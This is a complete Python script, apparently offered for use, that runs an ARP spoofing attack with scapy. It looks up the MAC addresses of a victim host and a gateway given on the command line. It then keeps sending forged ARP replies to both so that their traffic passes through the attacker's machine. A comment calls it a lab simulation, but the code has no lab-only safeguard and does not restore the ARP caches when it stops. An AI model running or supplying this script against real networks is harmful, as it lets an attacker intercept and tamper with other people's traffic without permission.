
#!/usr/bin/env python3
import sys
import time
from scapy.all import ARP, send, get_if_hwaddr, getmacbyip

if len(sys.argv) != 4:
    print("Usage: arp_spoof.py <iface> <victim_ip> <gateway_ip>")
    sys.exit(1)

iface = sys.argv[1]
victim_ip = sys.argv[2]
gateway_ip = sys.argv[3]

print("[*] Resolving MAC addresses...")

victim_mac = getmacbyip(victim_ip)
gateway_mac = getmacbyip(gateway_ip)
my_mac = get_if_hwaddr(iface)

if not victim_mac or not gateway_mac:
    print("[!] Cannot resolve endpoint MAC addresses.")
    print("[!] Check network connectivity and interface.")
    sys.exit(1)

print(f"iface={iface} my_mac={my_mac}")
print(f"victim={victim_ip}/{victim_mac}")
print(f"gateway={gateway_ip}/{gateway_mac}")

print("[*] ARP spoofing process started.")

try:
    while True:
        # Controlled lab simulation only.
        # Send forged ARP replies to the two lab endpoints.
        send(
            ARP(
                op=2,
                pdst=victim_ip,
                psrc=gateway_ip,
                hwdst=victim_mac,
                hwsrc=my_mac
            ),
            verbose=False
        )

        send(
            ARP(
                op=2,
                pdst=gateway_ip,
                psrc=victim_ip,
                hwdst=gateway_mac,
                hwsrc=my_mac
            ),
            verbose=False
        )

        time.sleep(2)

except KeyboardInterrupt:
    print("\n[*] ARP spoofing stopped.")
